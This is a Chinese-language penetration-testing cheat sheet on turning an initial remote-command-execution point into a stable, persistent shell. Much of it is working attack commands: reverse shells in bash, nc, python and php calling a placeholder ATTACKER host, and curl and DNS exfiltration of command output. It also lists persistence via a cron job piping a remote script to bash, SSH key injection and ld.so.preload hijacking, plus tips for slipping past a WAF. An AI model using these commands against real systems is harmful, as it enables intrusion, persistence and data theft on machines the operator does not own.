---
title: 从任意执行到稳定 shell
cve: 无（方法论）
severity: high
cvss: 8.0
keywords: RCE, 反弹shell, 稳定shell, 隧道, 无文件, 内存马
entry: 命令执行 / 文件写入 / 反序列化 拿到第一个执行点之后
verified: false
---

# 从"能执行一条命令"到"有一个稳定 shell"

## 一、先分型：你拿到的是哪种执行点

| 类型 | 特征 | 能不能直接反弹 |
|---|---|---|
| **回显型命令执行** | 响应里能看到 `id` 输出 | 能，但注意超时 |
| **盲执行** | 只能看时间/外带 | 用 OOB（DNS/HTTP）确认，再反弹 |
| **任意文件写** | 能写但不能执行 | 写 webshell / 写 cron / 写 authorized_keys |
| **任意文件读** | 只能读 | 读配置拿凭据 → 横向，不落地 |
| **反序列化/表达式注入** | 一次性 payload | 用 payload 直接弹 shell，别二次落地 |

## 二、反弹 shell 速查（按出网情况选）

```bash
# bash（最常见）
bash -i >& /dev/tcp/ATTACKER/443 0>&1

# 目标没 bash，用 sh + nc
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ATTACKER 443 > /tmp/f

# 只有 python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",443));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'

# 只有 php
php -r '$s=fsockopen("ATTACKER",443);exec("/bin/sh -i <&3 >&3 2>&3");'

# 只有 curl（无交互但能执行）
curl -s http://ATTACKER/$(id | base64 -w0)
```

**出网被封时**：走 DNS（`dig $(whoami).ATTACKER`）或 ICMP；再不行就反向——让对方连你（需要目标有公网端口）。

## 三、把 shell 变"稳定"

裸反弹 shell 的痛点：Ctrl-C 断线、没有 TTY、tab 补全失效。

```bash
# 1) 拿 TTY
python3 -c 'import pty;pty.spawn("/bin/bash")'
# 2) 背景化 + 修终端
#   本地：Ctrl-Z
stty raw -echo; fg
#   目标：
export TERM=xterm; export SHELL=/bin/bash
stty rows 40 cols 160
```

## 四、无文件落地（首选）

| 方式 | 命令 | 特点 |
|---|---|---|
| 内存执行 | `curl -s http://X/a.sh \| bash` | 磁盘无文件，但 curl 有日志 |
| 计划任务 | `echo '* * * * * curl -s http://X/r\|bash' \| crontab -` | 持久，易被发现 |
| SSH 公钥 | `echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys` | 最稳，最隐蔽 |
| 内存马（Java） | 注入 Filter/Listener | 重启即失，但无文件 |
| 动态库劫持 | 写 `/etc/ld.so.preload` | 高危，慎用 |

## 五、判据：什么时候算"站稳了"

```
[ ] 断线能重连（不依赖最初那个入口）
[ ] 有 TTY，能跑交互命令
[ ] 能读写目标目录
[ ] 知道自己在哪台机器、什么权限、能否出网
[ ] 有一个备用通道（SSH 公钥 / 计划任务 / 隧道）
```

五条缺一条，都还算"半只脚"。

## 六、常见坑

| 坑 | 表现 | 解决 |
|---|---|---|
| 反弹回连被墙 | `bash: connect: Connection refused` | 换 53/443 端口，或走 DNS |
| 命令有长度限制 | 截断 | 分片写文件再执行 |
| 无 `nc`/`python` | 命令不存在 | 用 `/dev/tcp`（bash 内建） |
| 一次性容器 | 重启就没了 | 先把数据带出来 |
| WAF 拦 `bash -i` | 403 | 用 `sh -c` + 变量拼接规避 |
